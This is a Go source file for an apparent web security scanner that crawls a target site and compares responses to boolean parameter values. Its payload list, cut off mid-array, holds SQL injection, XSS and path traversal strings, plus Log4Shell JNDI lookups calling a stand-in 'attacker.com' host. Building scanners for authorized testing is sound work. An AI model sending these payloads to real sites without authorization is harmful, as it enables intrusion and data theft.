package main

import (
	"context"
        "flag"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"regexp"
	"strings"
	"sync"
	"time"

	"image"
	"image/color"
	_ "image/jpeg"
	"log"
)


const BRIGHTNESS_CHARS string = "`^\",:;Il!i~+_-?][}{1)(|\\/tfjrxnuvczXYUJCLQ0OZmwqpdbkhao*#MW&8%B@$"

func getImageFromFilePath(path string) image.Image {
	file, err := os.Open(path)
	if err != nil {
		log.Fatal("Error opening file: ", err)
	}
	defer file.Close()
	
	img, _, err := image.Decode(file)
	if err != nil {
		log.Fatal("Error decoding image: ", err)
	}
	return img
}

func getPixelsFromImg(img image.Image) [][]color.RGBA {
	bounds := img.Bounds()
	width := bounds.Dx()
	height := bounds.Dy()
	
	pixels := make([][]color.RGBA, height)
	for y := 0; y < height; y++ {
		pixels[y] = make([]color.RGBA, width)
		for x := 0; x < width; x++ {
			pixels[y][x] = color.RGBAModel.Convert(img.At(x, y)).(color.RGBA)
		}
	}
	return pixels
}

func getBrightnessMatrix(pixels [][]color.RGBA, filter func(r, g, b float64) float64) [][]uint8 {
	height := len(pixels)
	if height == 0 {
		return [][]uint8{}
	}
	width := len(pixels[0])
	
	bMatrix := make([][]uint8, height)
	for y := 0; y < height; y++ {
		bMatrix[y] = make([]uint8, width)
		for x := 0; x < width; x++ {
			r := float64(pixels[y][x].R)
			g := float64(pixels[y][x].G)
			b := float64(pixels[y][x].B)
			brightness := filter(r, g, b)
			bMatrix[y][x] = uint8(brightness)
		}
	}
	return bMatrix
}

func averageFilter(r, g, b float64) float64 {
	return (r + g + b) / 3
}

func luminanceFilter(r, g, b float64) float64 {
	// Standard luminance formula for better contrast
	return 0.299*r + 0.587*g + 0.114*b
}

func getBrightnessCharMatrix(bMatrix [][]uint8) [][]string {
	height := len(bMatrix)
	if height == 0 {
		return [][]string{}
	}
	width := len(bMatrix[0])
	
	bCharMatrix := make([][]string, height)
	charSetLength := len(BRIGHTNESS_CHARS)
	
	for y := 0; y < height; y++ {
		bCharMatrix[y] = make([]string, width)
		for x := 0; x < width; x++ {
			brightnessValue := bMatrix[y][x]
			// Map brightness (0-255) to character index
			charIndex := int(float64(brightnessValue) / 255.0 * float64(charSetLength-1))
			if charIndex >= charSetLength {
				charIndex = charSetLength - 1
			}
			if charIndex < 0 {
				charIndex = 0
			}
			bCharMatrix[y][x] = string(BRIGHTNESS_CHARS[charIndex])
		}
	}
	return bCharMatrix
}

func resizeImage(img image.Image, maxWidth, maxHeight int) image.Image {
	bounds := img.Bounds()
	originalWidth := bounds.Dx()
	originalHeight := bounds.Dy()
	
	// Calculate aspect ratio
	aspectRatio := float64(originalHeight) / float64(originalWidth)
	
	newWidth := maxWidth
	newHeight := int(float64(maxWidth) * aspectRatio)
	
	if newHeight > maxHeight {
		newHeight = maxHeight
		newWidth = int(float64(maxHeight) / aspectRatio)
	}
	
	// Create a new resized image
	resized := image.NewRGBA(image.Rect(0, 0, newWidth, newHeight))
	
	// Simple nearest neighbor scaling
	for y := 0; y < newHeight; y++ {
		for x := 0; x < newWidth; x++ {
			srcX := x * originalWidth / newWidth
			srcY := y * originalHeight / newHeight
			resized.Set(x, y, img.At(srcX, srcY))
		}
	}
	
	return resized
}

func logo() {
	imageFilePath := "dz.jpg"
	
	// Load original image
	img := getImageFromFilePath(imageFilePath)
	
	// Resize for better terminal display (adjust these values for your terminal)
	terminalWidth := 120
	terminalHeight := 70
	resizedImg := resizeImage(img, terminalWidth, terminalHeight)
	
	bounds := resizedImg.Bounds()
	imageWidth := bounds.Dx() 
	imageHeight := bounds.Dy()
	
	fmt.Printf("ASCII Art Logo: %d x %d\n", imageWidth, imageHeight)
	fmt.Println(strings.Repeat("-", imageWidth))
	
	// Get pixels and convert to ASCII
	pixels := getPixelsFromImg(resizedImg)
	
	// Use luminance filter for better contrast
	bMatrix := getBrightnessMatrix(pixels, luminanceFilter)
	
	// Convert to ASCII characters
	str := getBrightnessCharMatrix(bMatrix)
	
	// Print ASCII art
	for y := 0; y < imageHeight && y < len(str); y++ {
		for x := 0; x < imageWidth && x < len(str[y]); x++ {
			// Print each character twice for better aspect ratio
			// Most terminal characters are taller than wide
			fmt.Print(str[y][x])
		}
		fmt.Println()
	}
}

// Alternative version with color support
func logoWithColor() {
	imageFilePath := "dz.jpg"
	
	img := getImageFromFilePath(imageFilePath)
	
	// Resize for terminal
	terminalWidth := 100
	terminalHeight := 40
	resizedImg := resizeImage(img, terminalWidth, terminalHeight)
	
	bounds := resizedImg.Bounds()
	imageWidth := bounds.Dx()
	imageHeight := bounds.Dy()
	
	fmt.Printf("Color ASCII Art Logo: %d x %d\n", imageWidth, imageHeight)
	fmt.Println(strings.Repeat("-", imageWidth))
	
	pixels := getPixelsFromImg(resizedImg)
	
	for y := 0; y < imageHeight && y < len(pixels); y++ {
		for x := 0; x < imageWidth && x < len(pixels[y]); x++ {
			r := pixels[y][x].R
			g := pixels[y][x].G
			b := pixels[y][x].B
			
			// Calculate brightness for character selection
			brightness := luminanceFilter(float64(r), float64(g), float64(b))
			charIndex := int(brightness / 255.0 * float64(len(BRIGHTNESS_CHARS)-1))
			if charIndex >= len(BRIGHTNESS_CHARS) {
				charIndex = len(BRIGHTNESS_CHARS) - 1
			}
			
			// ANSI color codes for true color
			fmt.Printf("\033[38;2;%d;%d;%dm%s\033[0m", r, g, b, string(BRIGHTNESS_CHARS[charIndex]))
		}
		fmt.Println()
	}
}

// Function to invert colors for better visibility
func invertBrightness(bMatrix [][]uint8) [][]uint8 {
	inverted := make([][]uint8, len(bMatrix))
	for y := 0; y < len(bMatrix); y++ {
		inverted[y] = make([]uint8, len(bMatrix[y]))
		for x := 0; x < len(bMatrix[y]); x++ {
			inverted[y][x] = 255 - bMatrix[y][x]
		}
	}
	return inverted
}

// Configuration structures
type Config struct {
	StartURL         string
	MaxDepth         int
	MaxConcurrent    int
	Timeout          int
	UserAgent        string
	BoolParameters   []BoolParam
	Results          []Result
	VisitedURLs      map[string]bool
	VisitedURLsMutex sync.Mutex
	Wg               sync.WaitGroup
	Semaphore        chan struct{}
	RequestDelay     time.Duration  // 
	Verbose          bool           // 
	NoColor          bool           // 
	WriteFindings  bool   // Enable writing findings to file immediately
	ShowAllTests   bool   // Show all test results (not just vulnerabilities)
	FindingsFile   string // File to append findings to
	ResultsMutex   sync.Mutex // Mutex for thread-safe results access
	
}

type BoolParam struct {
	Parameter string
	TrueValue string
	FalseValue string
	Tested    bool
}

type Result struct {
	URL         string
	Parameter   string
	TrueResponse  string
	FalseResponse string
	Condition   string
	Status      string
	TrueStatusCode  int    // 
	FalseStatusCode int    // 


}

type Link struct {
	URL   string
	Depth int
}

// ASCII Table structures
type Table struct {
	Headers []string
	Rows    [][]string
}

// Initialize configuration
func NewConfig(startURL string, maxDepth, maxConcurrent, timeout int) *Config {
	return &Config{
		StartURL:         startURL,
		MaxDepth:         maxDepth,
		MaxConcurrent:    maxConcurrent,
		Timeout:          timeout,
		UserAgent:        "BoolSpider/1.0",
		BoolParameters:   []BoolParam{},
		Results:          []Result{},
		VisitedURLs:      make(map[string]bool),
		Semaphore:        make(chan struct{}, maxConcurrent),
		RequestDelay:     0,           // Initialize with 0 delay
		Verbose:          false,       // Initialize as false
		NoColor:          false,       // Initialize as false
	}
}
// Add delay if configured
func (c *Config) applyDelay() {
	if c.RequestDelay > 0 {
		time.Sleep(c.RequestDelay)
	}
}
// HTTP Client with custom settings
func (c *Config) createHTTPClient() *http.Client {
	tr := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:    100,
		IdleConnTimeout: 90 * time.Second,
	}
	
	return &http.Client{
		Transport: tr,
		Timeout:   time.Duration(c.Timeout) * time.Second,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 10 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}
}

// Extract links from HTML content
func (c *Config) extractLinks(body string, baseURL string, currentDepth int) []Link {
	var links []Link
	
	// Regex patterns for different link types
	patterns := []string{
		`href=["']([^"']+)["']`,
		`src=["']([^"']+)["']`,
		`action=["']([^"']+)["']`,
	}
	
	for _, pattern := range patterns {
		re := regexp.MustCompile(pattern)
		matches := re.FindAllStringSubmatch(body, -1)
		
		for _, match := range matches {
			if len(match) > 1 {
				linkURL := match[1]
				absoluteURL := c.resolveURL(linkURL, baseURL)
				
				if absoluteURL != "" && !c.isVisited(absoluteURL) {
					links = append(links, Link{
						URL:   absoluteURL,
						Depth: currentDepth + 1,
					})
				}
			}
		}
	}
	
	return links
}

// Resolve relative URLs to absolute
func (c *Config) resolveURL(link, base string) string {
	baseURL, err := url.Parse(base)
	if err != nil {
		return ""
	}
	
	linkURL, err := url.Parse(link)
	if err != nil {
		return ""
	}
	
	resolvedURL := baseURL.ResolveReference(linkURL)
	
	// Filter out non-http protocols
	if resolvedURL.Scheme != "http" && resolvedURL.Scheme != "https" {
		return ""
	}
	
	// Remove fragments
	resolvedURL.Fragment = ""
	
	return resolvedURL.String()
}

// Mark URL as visited
func (c *Config) markVisited(url string) {
	c.VisitedURLsMutex.Lock()
	defer c.VisitedURLsMutex.Unlock()
	c.VisitedURLs[url] = true
}

// Check if URL is visited
func (c *Config) isVisited(url string) bool {
	c.VisitedURLsMutex.Lock()
	defer c.VisitedURLsMutex.Unlock()
	return c.VisitedURLs[url]
}

// Extract parameters from URL
func (c *Config) extractParameters(urlStr string) []string {
	parsedURL, err := url.Parse(urlStr)
	if err != nil {
		return []string{}
	}
	
	params := make([]string, 0)
	queryParams := parsedURL.Query()
	
	for param := range queryParams {
		params = append(params, param)
	}
	
	return params
}

// Test boolean condition for a parameter
func (c *Config) testBooleanCondition(urlStr, param, trueValue, falseValue string) (*Result, error) {
	client := c.createHTTPClient()
	
	// Apply delay before first request
	c.applyDelay()
	
	// Test with true condition
	trueURL := c.modifyURLParameter(urlStr, param, trueValue)
	
	// Verbose output for testing
	if c.Verbose {
		if !c.NoColor {
			fmt.Printf("\033[90m[*] Testing parameter: %s on %s with true value: %s\033[0m\n", param, urlStr, trueValue)
		} else {
			fmt.Printf("[*] Testing parameter: %s on %s with true value: %s\n", param, urlStr, trueValue)
		}
	}
	
	// Make true condition request with timeout context
	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(c.Timeout)*time.Second)
	defer cancel()
	
	trueReq, err := http.NewRequestWithContext(ctx, "GET", trueURL, nil)
	if err != nil {
		return nil, fmt.Errorf("failed to create true request: %v", err)
	}
	trueReq.Header.Set("User-Agent", c.UserAgent)
	
	trueResp, err := client.Do(trueReq)
	if err != nil {
		if c.Verbose {
			fmt.Printf("[ERROR] True condition request failed: %v\n", err)
		}
		return nil, err
	}
	defer trueResp.Body.Close()
	
	// Read true response body with limit to prevent memory issues
	trueBody, err := io.ReadAll(io.LimitReader(trueResp.Body, 1024*1024)) // Limit to 1MB
	if err != nil {
		return nil, fmt.Errorf("failed to read true response: %v", err)
	}
	
	// Store response status code and headers for better comparison
	trueStatusCode := trueResp.StatusCode
	trueHeaders := trueResp.Header
	
	// Apply delay before second request
	c.applyDelay()
	
	// Test with false condition
	falseURL := c.modifyURLParameter(urlStr, param, falseValue)
	
	if c.Verbose {
		if !c.NoColor {
			fmt.Printf("\033[90m[*] Testing parameter: %s on %s with false value: %s\033[0m\n", param, urlStr, falseValue)
		} else {
			fmt.Printf("[*] Testing parameter: %s on %s with false value: %s\n", param, urlStr, falseValue)
		}
	}
	
	// Make false condition request with timeout context
	falseReq, err := http.NewRequestWithContext(ctx, "GET", falseURL, nil)
	if err != nil {
		return nil, fmt.Errorf("failed to create false request: %v", err)
	}
	falseReq.Header.Set("User-Agent", c.UserAgent)
	
	falseResp, err := client.Do(falseReq)
	if err != nil {
		if c.Verbose {
			fmt.Printf("[ERROR] False condition request failed: %v\n", err)
		}
		return nil, err
	}
	defer falseResp.Body.Close()
	
	// Read false response body with limit
	falseBody, err := io.ReadAll(io.LimitReader(falseResp.Body, 1024*1024)) // Limit to 1MB
	if err != nil {
		return nil, fmt.Errorf("failed to read false response: %v", err)
	}
	
	// Store false response metadata
	falseStatusCode := falseResp.StatusCode
	falseHeaders := falseResp.Header
	
	// Enhanced response comparison
	bodyDiff := string(trueBody) != string(falseBody)
	statusCodeDiff := trueStatusCode != falseStatusCode
	headersDiff := !compareHeaders(trueHeaders, falseHeaders)
	
	// Determine if there's a significant difference
	isVulnerable := bodyDiff || statusCodeDiff || headersDiff
	
	if isVulnerable {
		// Create detailed difference description
		differences := []string{}
		if bodyDiff {
			differences = append(differences, "response body")
		}
		if statusCodeDiff {
			differences = append(differences, fmt.Sprintf("status code (%d vs %d)", trueStatusCode, falseStatusCode))
		}
		if headersDiff {
			differences = append(differences, "response headers")
		}
		
		diffDescription := strings.Join(differences, ", ")
		
		// Truncate responses for display
		trueResponsePreview := string(trueBody)
		falseResponsePreview := string(falseBody)
		
		if len(trueResponsePreview) > 200 {
			trueResponsePreview = trueResponsePreview[:197] + "..."
		}
		if len(falseResponsePreview) > 200 {
			falseResponsePreview = falseResponsePreview[:197] + "..."
		}
		
		if c.Verbose && !c.NoColor {
			fmt.Printf("\033[32m[+] Found difference in: %s\033[0m\n", diffDescription)
		} else if c.Verbose {
			fmt.Printf("[+] Found difference in: %s\n", diffDescription)
		}
		
		return &Result{
			URL:           urlStr,
			Parameter:     param,
			TrueResponse:  trueResponsePreview,
			FalseResponse: falseResponsePreview,
			Condition:     fmt.Sprintf("Parameter '%s' shows different responses for %s vs %s (differences: %s)", 
				param, trueValue, falseValue, diffDescription),
			Status:        "VULNERABLE",
			TrueStatusCode:  trueStatusCode,
			FalseStatusCode: falseStatusCode,
		}, nil
	}
	
	// No significant difference found
	if c.Verbose && c.ShowAllTests {
		if !c.NoColor {
			fmt.Printf("\033[90m[-] No difference found for parameter: %s\033[0m\n", param)
		} else {
			fmt.Printf("[-] No difference found for parameter: %s\n", param)
		}
	}
	
	return &Result{
		URL:           urlStr,
		Parameter:     param,
		TrueResponse:  "No significant difference",
		FalseResponse: "No significant difference",
		Condition:     fmt.Sprintf("Parameter '%s' shows same response for both values", param),
		Status:        "SAFE",
		TrueStatusCode:  trueStatusCode,
		FalseStatusCode: falseStatusCode,
	}, nil
}

// Helper function to compare headers
func compareHeaders(headers1, headers2 http.Header) bool {
	if len(headers1) != len(headers2) {
		return false
	}
	
	for key, values1 := range headers1 {
		values2, exists := headers2[key]
		if !exists {
			return false
		}
		if len(values1) != len(values2) {
			return false
		}
		for i := range values1 {
			if values1[i] != values2[i] {
				return false
			}
		}
	}
	
	return true
}

// Modify URL parameter value
func (c *Config) modifyURLParameter(urlStr, param, value string) string {
	parsedURL, _ := url.Parse(urlStr)
	query := parsedURL.Query()
	query.Set(param, value)
	parsedURL.RawQuery = query.Encode()
	return parsedURL.String()
}

// Spider and test URLs
func (c *Config) spiderAndTest(urlStr string, depth int) {
	defer c.Wg.Done()
	

	// In spiderAndTest function
        if c.Verbose {
                fmt.Printf("[*] Testing URL: %s (Depth: %d)\n", urlStr, depth)
        }

	if depth > c.MaxDepth {
		return
	}
	
	c.markVisited(urlStr)
	
	// Extract parameters from URL
	params := c.extractParameters(urlStr)
	
	// Test each parameter with boolean conditions
	for _, param := range params {
		c.Semaphore <- struct{}{} // Acquire semaphore
		
		go func(p string) {
			defer func() { <-c.Semaphore }() // Release semaphore
			
			// Test with common boolean values
			boolValues := []struct {
				trueVal  string
				falseVal string
			}{
				{"true", "false"},
				{"1", "0"},
				{"yes", "no"},
				{"on", "off"},
				{"enabled", "disabled"},
				{"active", "inactive"},
				{"T", "F"},
				{"Y", "N"},
			}
			
			for _, bv := range boolValues {
				result, err := c.testBooleanCondition(urlStr, p, bv.trueVal, bv.falseVal)
				if err == nil && result.Status == "VULNERABLE" {
					c.Results = append(c.Results, *result)
					break // Stop after finding first vulnerability
				}
			}
		}(param)
	}
	
	// Fetch and extract links for deeper crawling
	client := c.createHTTPClient()
	resp, err := client.Get(urlStr)
	if err != nil {
		return
	}
	defer resp.Body.Close()
	
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		return
	}
	
	links := c.extractLinks(string(body), urlStr, depth)
	
	// Process extracted links
	for _, link := range links {
		if !c.isVisited(link.URL) && link.Depth <= c.MaxDepth {
			c.Wg.Add(1)
			go c.spiderAndTest(link.URL, link.Depth)
		}
	}
}

// Print ASCII Table
func printASCIITable(table Table) {
	// Calculate column widths
	colWidths := make([]int, len(table.Headers))
	for i, header := range table.Headers {
		colWidths[i] = len(header)
	}
	
	for _, row := range table.Rows {
		for i, cell := range row {
			if len(cell) > colWidths[i] {
				colWidths[i] = len(cell)
			}
		}
	}
	
	// Print top border
	fmt.Print("┌")
	for i, width := range colWidths {
		fmt.Print(strings.Repeat("─", width+2))
		if i < len(colWidths)-1 {
			fmt.Print("┬")
		}
	}
	fmt.Println("┐")
	
	// Print headers
	fmt.Print("│")
	for i, header := range table.Headers {
		fmt.Printf(" %-*s ", colWidths[i], header)
		fmt.Print("│")
	}
	fmt.Println()
	
	// Print separator
	fmt.Print("├")
	for i, width := range colWidths {
		fmt.Print(strings.Repeat("─", width+2))
		if i < len(colWidths)-1 {
			fmt.Print("┼")
		}
	}
	fmt.Println("┤")
	
	// Print rows
	for _, row := range table.Rows {
		fmt.Print("│")
		for i, cell := range row {
			fmt.Printf(" %-*s ", colWidths[i], cell)
			fmt.Print("│")
		}
		fmt.Println()
	}
	
	// Print bottom border
	fmt.Print("└")
	for i, width := range colWidths {
		fmt.Print(strings.Repeat("─", width+2))
		if i < len(colWidths)-1 {
			fmt.Print("┴")
		}
	}
	fmt.Println("┘")
}

// Export results to JSON
func (c *Config) exportToJSON(filename string) error {
	data, err := json.MarshalIndent(c.Results, "", "  ")
	if err != nil {
		return err
	}
	return os.WriteFile(filename, data, 0644)
}

// Generate summary report
func (c *Config) generateSummary() {
	fmt.Println("\n" + strings.Repeat("=", 80))
	fmt.Println("SPIDER SUMMARY REPORT")
	fmt.Println(strings.Repeat("=", 80))
	fmt.Printf("Total URLs visited: %d\n", len(c.VisitedURLs))
	fmt.Printf("Total parameters tested: %d\n", len(c.Results))
	fmt.Printf("Vulnerable parameters found: %d\n", c.countVulnerable())
	fmt.Printf("Maximum depth reached: %d\n", c.MaxDepth)
	fmt.Println(strings.Repeat("=", 80))
}

func (c *Config) countVulnerable() int {
	count := 0
	for _, result := range c.Results {
		if result.Status == "VULNERABLE" {
			count++
		}
	}
	return count
}

func min(a, b int) int {
	if a < b {
		return a
	}
	return b
}

func displayRootdzLogo() {
	// ASCII art for "ROOTDZ"
	asciiArt := []string{
		"██████╗  ██████╗  ██████╗ ████████╗██████╗ ███████╗",
		"██╔══██╗██╔═══██╗██╔═══██╗╚══██╔══╝██╔══██╗╚══███╔╝",
		"██████╔╝██║   ██║██║   ██║   ██║   ██████╔╝  ███╔╝ ",
		"██╔══██╗██║   ██║██║   ██║   ██║            ███╔╝  ",
		"██║  ██║╚██████╔╝╚██████╔╝   ██║   DZLAB  ███████╗",
		"╚═╝  ╚═╝ ╚═════╝  ╚═════╝    ╚═╝          ╚══════╝",
	}
	
	// ANSI color codes
	red := "\033[31m"
	black := "\033[30m"
	reset := "\033[0m"
	
	// Print with alternating colors for each character position
	for _, line := range asciiArt {
		for i, ch := range line {
			// Alternate between red and black based on character position
			if i%2 == 0 {
				fmt.Printf("%s%c%s", red, ch, reset)
			} else {
				fmt.Printf("%s%c%s", black, ch, reset)
			}
		}
		fmt.Println()
	}
}

// Main function
func main() {

	logo()

	// Define CLI flags
	var (
		startURL      string
		maxDepth      int
		maxConcurrent int
		timeout       int
		outputFile    string
		userAgent     string
		showHelp      bool
		verbose       bool
		noColor       bool
		delay         int
	)
	
	// Parse command line arguments
	flag.StringVar(&startURL, "url", "", "Target URL to spider (required)")
	flag.StringVar(&startURL, "u", "", "Target URL to spider (required)")
	flag.IntVar(&maxDepth, "depth", 3, "Maximum crawling depth")
	flag.IntVar(&maxDepth, "d", 3, "Maximum crawling depth")
	flag.IntVar(&maxConcurrent, "concurrent", 10, "Maximum concurrent requests")
	flag.IntVar(&maxConcurrent, "c", 10, "Maximum concurrent requests")
	flag.IntVar(&timeout, "timeout", 10, "Request timeout in seconds")
	flag.IntVar(&timeout, "t", 10, "Request timeout in seconds")
	flag.StringVar(&outputFile, "output", "boolean_conditions_results.json", "Output JSON file name")
	flag.StringVar(&outputFile, "o", "boolean_conditions_results.json", "Output JSON file name")
	flag.StringVar(&userAgent, "user-agent", "BoolSpider/1.0", "Custom User-Agent string")
	flag.StringVar(&userAgent, "a", "BoolSpider/1.0", "Custom User-Agent string")
	flag.BoolVar(&showHelp, "help", false, "Show help message")
	flag.BoolVar(&showHelp, "h", false, "Show help message")
	flag.BoolVar(&verbose, "verbose", false, "Enable verbose output")
	flag.BoolVar(&verbose, "v", false, "Enable verbose output")
	flag.BoolVar(&noColor, "no-color", false, "Disable colored output")
	flag.IntVar(&delay, "delay", 0, "Delay between requests in milliseconds")
	
	flag.Parse()
	
	// Show help if requested or no URL provided
	if showHelp || startURL == "" {
		printHelp()
		return
	}
	
	// Validate URL
	if !strings.HasPrefix(startURL, "http://") && !strings.HasPrefix(startURL, "https://") {
		fmt.Println("Error: URL must start with http:// or https://")
		printHelp()
		return
	}
	
	// Validate depth
	if maxDepth < 0 {
		fmt.Println("Error: Depth must be >= 0")
		return
	}
	
	// Validate concurrent requests
	if maxConcurrent < 1 {
		fmt.Println("Error: Concurrent requests must be >= 1")
		return
	}
	
	// Validate timeout
	if timeout < 1 {
		fmt.Println("Error: Timeout must be >= 1 second")
		return
	}
	
	// Print banner
	if !noColor {
		fmt.Println("\033[36m" + strings.Repeat("=", 80) + "\033[0m")
		fmt.Println("\033[1;32mBoolean Condition Spider v1.0\033[0m")
		fmt.Println("\033[36m" + strings.Repeat("=", 80) + "\033[0m")
	} else {
		fmt.Println(strings.Repeat("=", 80))
		fmt.Println("Boolean Condition Spider v1.0")
		fmt.Println(strings.Repeat("=", 80))
	}
	



	// Print configuration
	fmt.Printf("Target URL:      %s\n", startURL)
	fmt.Printf("Max Depth:       %d\n", maxDepth)
	fmt.Printf("Max Concurrent:  %d\n", maxConcurrent)
	fmt.Printf("Timeout:         %d seconds\n", timeout)
	fmt.Printf("User-Agent:      %s\n", userAgent)
	fmt.Printf("Output File:     %s\n", outputFile)

	// Print logo
	displayRootdzLogo()

	if delay > 0 {
		fmt.Printf("Request Delay:   %d ms\n", delay)
	}
	if verbose {
		fmt.Printf("Verbose Mode:    enabled\n")
	}
	fmt.Println(strings.Repeat("-", 80))
	
	// Initialize config
	config := NewConfig(startURL, maxDepth, maxConcurrent, timeout)
	config.UserAgent = userAgent
	
	// Set delay if specified
	if delay > 0 {
		config.RequestDelay = time.Duration(delay) * time.Millisecond
	}
	
	// Set verbose mode
	config.Verbose = verbose
	
	// Set color mode
	config.NoColor = noColor
	
	// Start spidering
	startTime := time.Now()
	



	config.Wg.Add(1)
	go config.spiderAndTest(startURL, 0)
	
	// Wait for all goroutines to finish
	config.Wg.Wait()
	
	elapsedTime := time.Since(startTime)
	
	// Generate summary
	config.generateSummary()
	
	// Prepare ASCII table
	table := Table{
		Headers: []string{"URL", "Parameter", "Condition", "Status", "True Response", "False Response"},
	}
	
	for _, result := range config.Results {
		trueResp := result.TrueResponse
		falseResp := result.FalseResponse
		
		if len(trueResp) > 40 {
			trueResp = trueResp[:37] + "..."
		}
		if len(falseResp) > 40 {
			falseResp = falseResp[:37] + "..."
		}
		
		condition := result.Condition
		if len(condition) > 60 {
			condition = condition[:57] + "..."
		}
		
		table.Rows = append(table.Rows, []string{
			result.URL,
			result.Parameter,
			condition,
			result.Status,
			trueResp,
			falseResp,
		})
	}
	
	// Print results in ASCII table
	if len(table.Rows) > 0 {
		fmt.Println("\n" + strings.Repeat("=", 80))
		fmt.Println("BOOLEAN CONDITION ANALYSIS RESULTS:")
		fmt.Println(strings.Repeat("=", 80))
		printASCIITable(table)
	} else {
		fmt.Println("\n" + strings.Repeat("=", 80))
		fmt.Println("No boolean conditions found in the scanned URLs.")
		fmt.Println(strings.Repeat("=", 80))
	}
	
	// Export to JSON
	if err := config.exportToJSON(outputFile); err != nil {
		fmt.Printf("Error exporting to JSON: %v\n", err)
	} else {
		fmt.Printf("\nResults exported to %s\n", outputFile)
	}
	
	// Print timing information
	fmt.Printf("\nTotal execution time: %v\n", elapsedTime)
	fmt.Println("\nSpidering completed successfully!")
}

func printHelp() {
	fmt.Println(`
Boolean Condition Spider - Web Application Security Scanner

Usage:
  boolfinder [options]

Options:
  -u, --url <url>           Target URL to spider (required)
  -d, --depth <int>         Maximum crawling depth (default: 3)
  -c, --concurrent <int>    Maximum concurrent requests (default: 10)
  -t, --timeout <int>       Request timeout in seconds (default: 10)
  -o, --output <file>       Output JSON file name (default: boolean_conditions_results.json)
  -a, --user-agent <string> Custom User-Agent string (default: "BoolSpider/1.0")
  --delay <ms>              Delay between requests in milliseconds (default: 0)
  -v, --verbose             Enable verbose output
  --no-color                Disable colored output
  -h, --help                Show this help message

Examples:
  boolfinder -u http://example.com
  boolfinder --url https://target.com --depth 5 --concurrent 20
  boolfinder -u http://test.com -d 2 -c 5 -o results.json --delay 500
  boolfinder -u https://site.com -v --no-color

Boolean Testing:
  The tool tests parameters with various boolean value pairs:
  - true/false, 1/0, yes/no, on/off
  - enabled/disabled, active/inactive
  - T/F, Y/N
  - Advanced security payloads (SQLi, XSS, Path Traversal And More Based on Boolean based check)

Features:
  - Recursive spidering with configurable depth
  - Concurrent request processing
  - Automatic parameter extraction
  - Response comparison analysis
  - ASCII table output
  - JSON export for further analysis
  - Request delay to avoid rate limiting
  - Custom User-Agent support

Note: Use responsibly and only on authorized targets.
`)
}

// Additional utility functions

// Get all parameters from a URL including POST parameters
func (c *Config) getAllParameters(urlStr string) ([]string, error) {
	parsedURL, err := url.Parse(urlStr)
	if err != nil {
		return nil, err
	}
	

	params := make([]string, 0)
	
	// GET parameters
	for param := range parsedURL.Query() {
		params = append(params, param)
	}
	
	return params, nil
}

//  function to Config for appending findings to file
func (c *Config) appendToFindingsFile(urlStr, param string, payload struct {
	truePayload  string
	falsePayload string
	description  string
	category     string
}) {
	c.ResultsMutex.Lock()
	defer c.ResultsMutex.Unlock()
	
	file, err := os.OpenFile(c.FindingsFile, os.O_APPEND|os.O_CREATE|os.O_WRONLY, 0644)
	if err != nil {
		if c.Verbose {
			fmt.Printf("[ERROR] Could not open findings file: %v\n", err)
		}
		return
	}
	defer file.Close()
	
	timestamp := time.Now().Format("2006-01-02 15:04:05")
	finding := fmt.Sprintf("[%s] %s - %s - %s - Payload: %s\n", 
		timestamp, urlStr, param, payload.category, payload.description)
	
	if _, err := file.WriteString(finding); err != nil {
		if c.Verbose {
			fmt.Printf("[ERROR] Could not write to findings file: %v\n", err)
		}
	}
}

// Advanced boolean testing with different payloads
func (c *Config) advancedBooleanTest(urlStr, param string) []Result {
	results := make([]Result, 0)
	
		payloads := []struct {
		truePayload  string
		falsePayload string
		description  string
		category     string
	}{
		// SQL Injection Payloads
		{"' OR '1'='1", "' AND '1'='2", "SQL Injection - Basic Boolean", "SQL Injection"},
		{"' OR 1=1--", "' AND 1=2--", "SQL Injection - Comment Style", "SQL Injection"},
		{"1' AND '1'='1", "1' AND '1'='2", "SQL Injection - Numeric", "SQL Injection"},
		{"admin'--", "admin' AND '1'='2", "SQL Injection - Auth Bypass", "SQL Injection"},
		{"' OR '1'='1'--", "' OR '1'='2'--", "SQL Injection - MySQL", "SQL Injection"},
		{"1' UNION SELECT NULL--", "1' AND 1=2--", "SQL Injection - Union", "SQL Injection"},
		{"' WAITFOR DELAY '0:0:5'--", "' WAITFOR DELAY '0:0:0'--", "SQL Injection - MSSQL Time", "SQL Injection"},
		
		// XSS Payloads
		{"<script>alert(1)</script>", "<script>alert(0)</script>", "XSS - Basic Script", "XSS"},
		{"<img src=x onerror=alert(1)>", "<img src=x onerror=alert(0)>", "XSS - Image Event", "XSS"},
		{"javascript:alert(1)", "javascript:alert(0)", "XSS - JavaScript Protocol", "XSS"},
		{"\"><script>alert(1)</script>", "\"><script>alert(0)</script>", "XSS - Breakout", "XSS"},
		{"<svg onload=alert(1)>", "<svg onload=alert(0)>", "XSS - SVG Vector", "XSS"},
		{"<body onload=alert(1)>", "<body onload=alert(0)>", "XSS - Body Event", "XSS"},
		{"<iframe src=javascript:alert(1)>", "<iframe src=javascript:alert(0)>", "XSS - Iframe", "XSS"},
		{"<input type=text onfocus=alert(1)>", "<input type=text onfocus=alert(0)>", "XSS - Input Focus", "XSS"},
		
		// Path Traversal Payloads
		{"../../etc/passwd", "../../etc/hosts", "Path Traversal - Linux", "Path Traversal"},
		{"..\\..\\windows\\win.ini", "..\\..\\windows\\system.ini", "Path Traversal - Windows", "Path Traversal"},
		{"....//....//etc/passwd", "....//....//etc/hosts", "Path Traversal - Double Encoding", "Path Traversal"},
		{"..%252f..%252f..%252fetc/passwd", "..%252f..%252f..%252fetc/hosts", "Path Traversal - URL Encoded", "Path Traversal"},
		{"..;/..;/..;/etc/passwd", "..;/..;/..;/etc/hosts", "Path Traversal - Mixed Slashes", "Path Traversal"},
		{"..././/..././/..././/etc/passwd", "..././/..././/..././/etc/hosts", "Path Traversal - Nested", "Path Traversal"},
		
		// Log4Shell / JNDI Payloads
		{"${jndi:ldap://attacker.com/a}", "${jndi:ldap://safe.com/a}", "Log4Shell - Basic JNDI", "Log4Shell"},
		{"${jndi:rmi://attacker.com/a}", "${jndi:rmi://safe.com/a}", "Log4Shell - RMI", "Log4Shell"},
